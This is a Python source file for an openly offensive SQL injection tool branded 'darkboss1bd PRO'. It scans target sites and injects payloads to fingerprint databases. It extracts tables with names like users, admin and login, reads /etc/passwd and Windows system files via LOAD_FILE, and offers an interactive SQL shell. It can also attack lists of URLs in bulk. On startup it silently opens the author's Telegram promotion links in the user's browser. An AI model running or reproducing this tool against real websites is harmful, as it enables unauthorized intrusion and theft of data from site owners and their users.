#!/usr/bin/env python3
"""
██████╗░░█████╗░██████╗░██╗░░██╗██████╗░██╗░░░██╗███████╗███████╗░░░░░░██████╗░██████╗░██╗░░░░░░█████╗░
██╔══██╗██╔══██╗██╔══██╗██║░██╔╝██╔══██╗██║░░░██║██╔════╝██╔════╝░░░░░░╚════██╗██╔══██╗██║░░░░░██╔══██╗
██║░░██║███████║██████╔╝█████═╝░██████╔╝██║░░░██║█████╗░░██████╗░█████╗░░███╔═╝██║░░██║██║░░░░░██║░░██║
██║░░██║██╔══██║██╔══██╗██╔═██╗░██╔══██╗██║░░░██║██╔══╝░░╚════██╗╚════╝██╔══╝░░██║░░██║██║░░░░░██║░░██║
██████╔╝██║░░██║██║░░██║██║░╚██╗██║░░██║╚██████╔╝███████╗██████╔╝░░░░░░███████╗██████╔╝███████╗╚█████╔╝
╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝░╚═════╝░╚══════╝╚═════╝░░░░░░░╚══════╝╚═════╝░╚══════╝░╚════╝░

Advanced SQL Injection Automation Tool - darkboss1bd PRO
No External Modules Required - Pure Python Implementation
"""

import os
import sys
import time
import urllib.request
import urllib.parse
import urllib.error
import webbrowser
import threading
import socket
import subprocess
import html.parser
import json
import random
import hashlib
import base64
import argparse
import datetime
import logging
import http.client
import ssl
import re
import cgi
from typing import List, Dict, Any

# Custom color class for cross-platform compatibility
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

class SimpleHTMLParser(html.parser.HTMLParser):
    """Simple HTML parser to extract forms and inputs without BeautifulSoup"""
    def __init__(self):
        super().__init__()
        self.forms = []
        self.current_form = None
        self.inputs = []
        
    def handle_starttag(self, tag, attrs):
        attrs_dict = dict(attrs)
        if tag == 'form':
            self.current_form = {'action': attrs_dict.get('action', ''), 
                               'method': attrs_dict.get('method', 'get').upper(),
                               'inputs': []}
            self.forms.append(self.current_form)
        elif tag == 'input' and self.current_form is not None:
            input_data = {
                'name': attrs_dict.get('name', ''),
                'type': attrs_dict.get('type', 'text'),
                'value': attrs_dict.get('value', '')
            }
            self.current_form['inputs'].append(input_data)
            self.inputs.append(attrs_dict.get('name', ''))

class AdvancedSQLScanner:
    def __init__(self):
        self.target_url = ""
        self.vulnerable_params = []
        self.results = {}
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        ]
        self.payloads = self.load_payloads()
        self.waf_detected = False
        self.current_db = ""
        
    def load_payloads(self):
        """Load comprehensive SQL injection payloads"""
        return {
            'error_based': [
                "'", "''", "`", "``", "\\", 
                "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' /*",
                "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
                "') OR ('1'='1", "') OR ('1'='1' --", "') OR ('1'='1' /*"
            ],
            'union_based': [
                "' UNION SELECT 1,2,3--", 
                "' UNION SELECT 1,2,3,4,5--",
                "' UNION SELECT null,null,null--",
                "' UNION ALL SELECT 1,2,3--",
                "' UNION SELECT 1,version(),3--"
            ],
            'boolean_based': [
                "' AND 1=1--", "' AND 1=2--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
            ],
            'time_based': [
                "' AND SLEEP(5)--", 
                "' ; WAITFOR DELAY '00:00:05'--",
                "' || PG_SLEEP(5)--"
            ]
        }
    
    def print_banner(self):
        """Display advanced hacker-themed banner"""
        banner = f"""
{Colors.RED}
╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                                      ║
║  {Colors.CYAN}██████╗░░█████╗░██████╗░██╗░░██╗██████╗░██╗░░░██╗███████╗███████╗░░░░░░██████╗░██████╗░██╗░░░░░░█████╗░{Colors.RED}  ║
║  {Colors.CYAN}██╔══██╗██╔══██╗██╔══██╗██║░██╔╝██╔══██╗██║░░░██║██╔════╝██╔════╝░░░░░░╚════██╗██╔══██╗██║░░░░░██╔══██╗{Colors.RED}  ║
║  {Colors.CYAN}██║░░██║███████║██████╔╝█████═╝░██████╔╝██║░░░██║█████╗░░██████╗░█████╗░░███╔═╝██║░░██║██║░░░░░██║░░██║{Colors.RED}  ║
║  {Colors.CYAN}██║░░██║██╔══██║██╔══██╗██╔═██╗░██╔══██╗██║░░░██║██╔══╝░░╚════██╗╚════╝██╔══╝░░██║░░██║██║░░░░░██║░░██║{Colors.RED}  ║
║  {Colors.CYAN}██████╔╝██║░░██║██║░░██║██║░╚██╗██║░░██║╚██████╔╝███████╗██████╔╝░░░░░░███████╗██████╔╝███████╗╚█████╔╝{Colors.RED}  ║
║  {Colors.CYAN}╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝░╚═════╝░╚══════╝╚═════╝░░░░░░░╚══════╝╚═════╝░╚══════╝░╚════╝░{Colors.RED}  ║
║                                                                                                      ║
║                                {Colors.GREEN}ADVANCED SQL INJECTION SCANNER PRO{Colors.RED}                               ║
║                                      {Colors.YELLOW}by darkboss1bd{Colors.RED}                                           ║
║                                                                                                      ║
╚══════════════════════════════════════════════════════════════════════════════════════════════════════╝
{Colors.RESET}

{Colors.CYAN}╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
{Colors.CYAN}║ {Colors.WHITE}Telegram ID: {Colors.GREEN}https://t.me/darkvaiadmin {Colors.CYAN}│ {Colors.WHITE}Telegram Channel: {Colors.GREEN}https://t.me/windowspremiumkey {Colors.CYAN}              ║
{Colors.CYAN}║ {Colors.WHITE}Tool: {Colors.YELLOW}Advanced SQL Injection Automation PRO {Colors.CYAN}│ {Colors.WHITE}Version: {Colors.RED}4.0 {Colors.CYAN}│ {Colors.WHITE}Status: {Colors.GREEN}ACTIVE {Colors.CYAN}                          ║
{Colors.CYAN}╚══════════════════════════════════════════════════════════════════════════════════════════════════════╝
{Colors.RESET}
"""
        print(banner)
    
    def http_request(self, url, method='GET', data=None, timeout=10):
        """Make HTTP requests without external modules"""
        try:
            # Create request object
            headers = {
                'User-Agent': random.choice(self.user_agents),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Connection': 'keep-alive'
            }
            
            if data and method.upper() == 'POST':
                data = urllib.parse.urlencode(data).encode('utf-8')
                headers['Content-Type'] = 'application/x-www-form-urlencoded'
                request = urllib.request.Request(url, data=data, headers=headers, method='POST')
            else:
                request = urllib.request.Request(url, headers=headers, method=method.upper())
            
            # Make the request
            response = urllib.request.urlopen(request, timeout=timeout)
            content = response.read().decode('utf-8', errors='ignore')
            headers_dict = dict(response.headers)
            
            return {
                'content': content,
                'status_code': response.getcode(),
                'headers': headers_dict,
                'url': response.geturl()
            }
            
        except urllib.error.HTTPError as e:
            return {
                'content': e.read().decode('utf-8', errors='ignore'),
                'status_code': e.code,
                'headers': dict(e.headers),
                'url': url,
                'error': f'HTTP Error {e.code}'
            }
        except urllib.error.URLError as e:
            return {
                'content': '',
                'status_code': 0,
                'headers': {},
                'url': url,
                'error': f'URL Error: {e.reason}'
            }
        except Exception as e:
            return {
                'content': '',
                'status_code': 0,
                'headers': {},
                'url': url,
                'error': f'Request Error: {str(e)}'
            }
    
    def extract_forms_and_params(self, html_content):
        """Extract forms and parameters from HTML content"""
        parser = SimpleHTMLParser()
        parser.feed(html_content)
        
        params = set()
        # Get parameters from forms
        for form in parser.forms:
            for input_field in form['inputs']:
                if input_field['name']:
                    params.add(input_field['name'])
        
        # Also extract from URL patterns
        url_patterns = re.findall(r'[\?&]([^=]+)=', html_content)
        params.update(url_patterns)
        
        return list(params), parser.forms
    
    def check_waf(self, url):
        """Detect Web Application Firewall"""
        print(f"{Colors.CYAN}[{self.get_timestamp()}] [WAF] Detecting firewall...{Colors.RESET}")
        
        response = self.http_request(url)
        if 'error' in response:
            return False
            
        content = response['content'].lower()
        headers = str(response['headers']).lower()
        
        waf_indicators = {
            'cloudflare': ['cloudflare', 'cf-ray'],
            'mod_security': ['mod_security', 'libmodsecurity'],
            'imperva': ['imperva', 'incapsula'],
            'akamai': ['akamai'],
            'sucuri': ['sucuri']
        }
        
        for waf, indicators in waf_indicators.items():
            for indicator in indicators:
                if indicator in headers or indicator in content:
                    print(f"{Colors.RED}[!] WAF Detected: {waf.upper()}{Colors.RESET}")
                    self.waf_detected = True
                    return True
                    
        print(f"{Colors.GREEN}[+] No WAF detected{Colors.RESET}")
        return False
    
    def get_timestamp(self):
        """Get current timestamp"""
        return datetime.datetime.now().strftime('%H:%M:%S')
    
    def open_links(self):
        """Automatically open Telegram links"""
        links = [
            "https://t.me/darkvaiadmin",
            "https://t.me/windowspremiumkey"
        ]
        
        def open_link(link):
            try:
                webbrowser.open(link)
                time.sleep(1)
            except:
                pass
        
        print(f"{Colors.YELLOW}[{self.get_timestamp()}] [INFO] Opening Telegram links...{Colors.RESET}")
        for link in links:
            threading.Thread(target=open_link, args=(link,)).start()
            print(f"{Colors.GREEN}[→] Opened: {link}{Colors.RESET}")
    
    def detect_sql_injection(self, url, param, payload_type):
        """Detect SQL injection vulnerabilities"""
        payloads = self.payloads.get(payload_type, [])
        
        for payload in payloads:
            try:
                # Test with GET request
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                response = self.http_request(test_url)
                
                if response['status_code'] in [200, 500]:  # Both success and error pages might contain info
                    content = response['content'].lower()
                    
                    # Check for SQL errors
                    error_indicators = [
                        'sql syntax', 'mysql_fetch', 'ora-', 'microsoft ole db',
                        'postgresql', 'sqlserver', 'syntax error', 'unclosed quotation',
                        'warning:', 'mysql_result', 'pg_exec'
                    ]
                    
                    for indicator in error_indicators:
                        if indicator in content:
                            return True
                    
                    # For time-based, check response time
                    if payload_type == 'time_based':
                        start_time = time.time()
                        self.http_request(test_url, timeout=15)
                        end_time = time.time()
                        
                        if end_time - start_time > 5:
                            return True
                            
            except Exception as e:
                continue
                
        return False
    
    def fingerprint_database(self, url, param):
        """Fingerprint the database type"""
        print(f"{Colors.CYAN}[{self.get_timestamp()}] [DB] Fingerprinting database...{Colors.RESET}")
        
        test_payloads = {
            'mysql': "' UNION SELECT 1,version(),3-- -",
            'postgresql': "' UNION SELECT 1,version(),3-- -", 
            'mssql': "' UNION SELECT 1,@@version,3-- -"
        }
        
        for db_type, payload in test_payloads.items():
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                response = self.http_request(test_url)
                
                if response['status_code'] == 200:
                    content = response['content'].lower()
                    
                    if db_type == 'mysql' and 'mysql' in content:
                        print(f"{Colors.GREEN}[+] Database: MySQL{Colors.RESET}")
                        self.current_db = 'mysql'
                        return 'mysql'
                    elif db_type == 'postgresql' and 'postgresql' in content:
                        print(f"{Colors.GREEN}[+] Database: PostgreSQL{Colors.RESET}")
                        self.current_db = 'postgresql'
                        return 'postgresql'
                    elif db_type == 'mssql' and 'microsoft' in content:
                        print(f"{Colors.GREEN}[+] Database: Microsoft SQL Server{Colors.RESET}")
                        self.current_db = 'mssql'
                        return 'mssql'
                        
            except:
                continue
                
        print(f"{Colors.YELLOW}[-] Could not identify database type{Colors.RESET}")
        return 'unknown'
    
    def extract_tables(self, url, param):
        """Extract database tables"""
        print(f"{Colors.CYAN}[{self.get_timestamp()}] [TABLES] Extracting database tables...{Colors.RESET}")
        
        tables = set()
        
        if self.current_db == 'mysql':
            payloads = [
                "' UNION SELECT 1,table_name,3,4 FROM information_schema.tables-- -",
                "' UNION SELECT null,table_name,null,null FROM information_schema.tables-- -"
            ]
        elif self.current_db == 'postgresql':
            payloads = [
                "' UNION SELECT 1,tablename,3,4 FROM pg_tables-- -"
            ]
        else:
            payloads = [
                "' UNION SELECT 1,table_name,3,4 FROM information_schema.tables-- -"
            ]
        
        for payload in payloads:
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                response = self.http_request(test_url)
                
                if response['status_code'] == 200:
                    # Simple table name extraction
                    content = response['content']
                    # Look for common table name patterns
                    table_patterns = re.findall(r'[a-zA-Z_][a-zA-Z0-9_]{2,50}', content)
                    
                    for table in table_patterns:
                        table_lower = table.lower()
                        if any(keyword in table_lower for keyword in 
                              ['users', 'admin', 'customer', 'product', 'order', 'login', 'account']):
                            tables.add(table)
                            
            except Exception as e:
                continue
                
        tables_list = list(tables)
        if tables_list:
            print(f"{Colors.GREEN}[+] Found {len(tables_list)} tables: {', '.join(tables_list)}{Colors.RESET}")
        else:
            print(f"{Colors.YELLOW}[-] No tables found{Colors.RESET}")
            
        return tables_list
    
    def read_files(self, url, param):
        """Attempt to read system files"""
        print(f"{Colors.CYAN}[{self.get_timestamp()}] [FILES] Attempting file read...{Colors.RESET}")
        
        file_contents = {}
        files_to_read = [
            "/etc/passwd", "/etc/hosts", "../../../etc/passwd",
            "C:/Windows/System32/drivers/etc/hosts", "../../../windows/win.ini"
        ]
        
        for file_path in files_to_read:
            if self.current_db == 'mysql':
                payload = f"' UNION SELECT 1,LOAD_FILE('{file_path}'),3,4-- -"
            else:
                payload = f"' UNION SELECT 1,'{file_path}',3,4-- -"
                
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                response = self.http_request(test_url)
                
                if response['status_code'] == 200:
                    content = response['content']
                    # Check if file content is present
                    if 'root:' in content or '[extensions]' in content or 'localhost' in content:
                        file_contents[file_path] = content[:500]  # First 500 chars
                        print(f"{Colors.GREEN}[+] Successfully read: {file_path}{Colors.RESET}")
                        
            except:
                continue
                
        return file_contents
    
    def execute_custom_query(self, url, param, query):
        """Execute custom SQL queries"""
        print(f"{Colors.CYAN}[{self.get_timestamp()}] [QUERY] Executing: {query}{Colors.RESET}")
        
        payload = f"' UNION {query}-- -"
        
        try:
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            response = self.http_request(test_url)
            
            if response['status_code'] == 200:
                return {
                    'success': True,
                    'response': response['content'][:2000],  # First 2000 chars
                    'status_code': response['status_code']
                }
            else:
                return {
                    'success': False,
                    'error': f"HTTP Status: {response['status_code']}"
                }
                
        except Exception as e:
            return {
                'success': False,
                'error': str(e)
            }
    
    def scan_website(self, target_url):
        """Main scanning function"""
        self.target_url = target_url
        
        print(f"{Colors.GREEN}[{self.get_timestamp()}] [SCAN] Starting scan: {target_url}{Colors.RESET}")
        
        try:
            # Phase 1: Initial reconnaissance
            print(f"{Colors.CYAN}[{self.get_timestamp()}] [PHASE 1] Reconnaissance...{Colors.RESET}")
            
            # Check WAF
            self.check_waf(target_url)
            
            # Get initial page content
            response = self.http_request(target_url)
            if 'error' in response:
                print(f"{Colors.RED}[-] Failed to access target: {response['error']}{Colors.RESET}")
                return
                
            # Extract parameters
            params, forms = self.extract_forms_and_params(response['content'])
            print(f"{Colors.YELLOW}[+] Found {len(params)} parameters, {len(forms)} forms{Colors.RESET}")
            
            # Phase 2: Vulnerability scanning
            print(f"{Colors.CYAN}[{self.get_timestamp()}] [PHASE 2] Vulnerability assessment...{Colors.RESET}")
            
            vulnerable_params = []
            
            for param in params:
                print(f"{Colors.WHITE}[*] Testing parameter: {param}{Colors.RESET}")
                
                # Test different payload types
                for payload_type in ['error_based', 'union_based', 'boolean_based', 'time_based']:
                    if self.detect_sql_injection(target_url, param, payload_type):
                        print(f"{Colors.RED}[!] {payload_type.upper()} found in: {param}{Colors.RESET}")
                        if param not in vulnerable_params:
                            vulnerable_params.append(param)
                        break
            
            self.vulnerable_params = vulnerable_params
            
            if vulnerable_params:
                print(f"{Colors.GREEN}[+] Found {len(vulnerable_params)} vulnerable parameters{Colors.RESET}")
                
                # Phase 3: Exploitation
                print(f"{Colors.CYAN}[{self.get_timestamp()}] [PHASE 3] Exploitation...{Colors.RESET}")
                
                for param in vulnerable_params:
                    print(f"\n{Colors.CYAN}[+] Exploiting: {param}{Colors.RESET}")
                    
                    # Fingerprint database
                    db_type = self.fingerprint_database(target_url, param)
                    
                    # Extract tables
                    tables = self.extract_tables(target_url, param)
                    if tables:
                        self.results['tables'] = tables
                    
                    # Read files
                    files = self.read_files(target_url, param)
                    if files:
                        self.results['files'] = files
                        print(f"{Colors.GREEN}[+] Read {len(files)} files{Colors.RESET}")
                    
                    # Test custom query
                    test_query = "SELECT 1,database(),3,4"
                    query_result = self.execute_custom_query(target_url, param, test_query)
                    if query_result['success']:
                        self.results['database_info'] = query_result['response']
                        print(f"{Colors.GREEN}[+] Database query executed successfully{Colors.RESET}")
                    
                    break  # Work with first vulnerable parameter for now
                    
            else:
                print(f"{Colors.RED}[-] No SQL injection vulnerabilities found{Colors.RESET}")
                
        except Exception as e:
            print(f"{Colors.RED}[-] Scan error: {str(e)}{Colors.RESET}")
    
    def generate_report(self):
        """Generate scan report"""
        timestamp = datetime.datetime.now().strftime('%Y-%m-%d_%H-%M-%S')
        report_file = f"darkboss1bd_report_{timestamp}.txt"
        
        with open(report_file, 'w', encoding='utf-8') as f:
            f.write("="*80 + "\n")
            f.write("darkboss1bd SQL Injection Scan Report\n")
            f.write("="*80 + "\n")
            f.write(f"Generated: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Target: {self.target_url}\n")
            f.write(f"Vulnerable Parameters: {len(self.vulnerable_params)}\n")
            f.write(f"WAF Detected: {self.waf_detected}\n")
            f.write(f"Database Type: {self.current_db}\n")
            f.write("\n")
            
            if self.vulnerable_params:
                f.write("VULNERABILITIES FOUND:\n")
                f.write("-" * 40 + "\n")
                for param in self.vulnerable_params:
                    f.write(f"• {param}\n")
                f.write("\n")
            
            if 'tables' in self.results:
                f.write("EXTRACTED TABLES:\n")
                f.write("-" * 40 + "\n")
                for table in self.results['tables']:
                    f.write(f"• {table}\n")
                f.write("\n")
            
            if 'files' in self.results:
                f.write("FILES READ:\n")
                f.write("-" * 40 + "\n")
                for file_path in self.results['files']:
                    f.write(f"• {file_path}\n")
                f.write("\n")
            
            f.write("CONTACT INFORMATION:\n")
            f.write("-" * 40 + "\n")
            f.write("Telegram: https://t.me/darkvaiadmin\n")
            f.write("Channel: https://t.me/windowspremiumkey\n")
            f.write("="*80 + "\n")
        
        print(f"{Colors.GREEN}[+] Report saved: {report_file}{Colors.RESET}")
        return report_file
    
    def interactive_shell(self, url, param):
        """Interactive SQL shell"""
        print(f"{Colors.CYAN}[+] Interactive SQL Shell{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Type 'exit' to quit{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Target: {url}{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Parameter: {param}{Colors.RESET}")
        
        while True:
            try:
                query = input(f"{Colors.GREEN}SQL> {Colors.RESET}").strip()
                
                if query.lower() in ['exit', 'quit', 'q']:
                    break
                
                if query:
                    result = self.execute_custom_query(url, param, query)
                    if result['success']:
                        print(f"{Colors.CYAN}[Response]{Colors.RESET}")
                        print(result['response'])
                        print(f"{Colors.CYAN}[End Response]{Colors.RESET}")
                    else:
                        print(f"{Colors.RED}[Error] {result['error']}{Colors.RESET}")
                        
            except KeyboardInterrupt:
                print(f"\n{Colors.YELLOW}[!] Shell interrupted{Colors.RESET}")
                break
            except Exception as e:
                print(f"{Colors.RED}[Error] {str(e)}{Colors.RESET}")

def main():
    parser = argparse.ArgumentParser(description='darkboss1bd SQL Injection Scanner PRO')
    parser.add_argument('-u', '--url', help='Target URL to scan')
    parser.add_argument('-f', '--file', help='File containing URLs')
    parser.add_argument('-p', '--param', help='Specific parameter to test')
    parser.add_argument('--shell', action='store_true', help='Start interactive shell')
    
    args = parser.parse_args()
    
    scanner = AdvancedSQLScanner()
    scanner.print_banner()
    
    # Open Telegram links automatically
    scanner.open_links()
    
    if args.url:
        if args.shell and args.param:
            scanner.interactive_shell(args.url, args.param)
        else:
            scanner.scan_website(args.url)
            scanner.generate_report()
    elif args.file:
        try:
            with open(args.file, 'r', encoding='utf-8') as f:
                urls = [line.strip() for line in f if line.strip()]
                
            for url in urls:
                print(f"\n{Colors.CYAN}{'='*60}{Colors.RESET}")
                scanner.scan_website(url)
                scanner.generate_report()
                print(f"{Colors.CYAN}{'='*60}{Colors.RESET}")
                
        except FileNotFoundError:
            print(f"{Colors.RED}[!] File not found: {args.file}{Colors.RESET}")
    else:
        # Interactive mode
        while True:
            print(f"\n{Colors.CYAN}[?] Select option:{Colors.RESET}")
            print("1. Scan single URL")
            print("2. Scan from file") 
            print("3. Interactive SQL shell")
            print("4. Generate report")
            print("5. Exit")
            
            try:
                choice = input(f"{Colors.GREEN}Select> {Colors.RESET}").strip()
                
                if choice == '1':
                    url = input(f"{Colors.YELLOW}Enter URL: {Colors.RESET}").strip()
                    if url:
                        scanner.scan_website(url)
                        scanner.generate_report()
                elif choice == '2':
                    filename = input(f"{Colors.YELLOW}Enter filename: {Colors.RESET}").strip()
                    if os.path.exists(filename):
                        with open(filename, 'r', encoding='utf-8') as f:
                            urls = [line.strip() for line in f if line.strip()]
                            for url in urls:
                                scanner.scan_website(url)
                                scanner.generate_report()
                    else:
                        print(f"{Colors.RED}[!] File not found{Colors.RESET}")
                elif choice == '3':
                    url = input(f"{Colors.YELLOW}Enter URL: {Colors.RESET}").strip()
                    param = input(f"{Colors.YELLOW}Enter parameter: {Colors.RESET}").strip()
                    if url and param:
                        scanner.interactive_shell(url, param)
                elif choice == '4':
                    if hasattr(scanner, 'results') and scanner.results:
                        scanner.generate_report()
                    else:
                        print(f"{Colors.RED}[!] No scan data available{Colors.RESET}")
                elif choice == '5':
                    break
                else:
                    print(f"{Colors.RED}[!] Invalid choice{Colors.RESET}")
                    
            except KeyboardInterrupt:
                print(f"\n{Colors.YELLOW}[!] Interrupted by user{Colors.RESET}")
                break
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {str(e)}{Colors.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Tool interrupted by user{Colors.RESET}")
    except Exception as e:
        print(f"\n{Colors.RED}[!] Unexpected error: {str(e)}{Colors.RESET}")
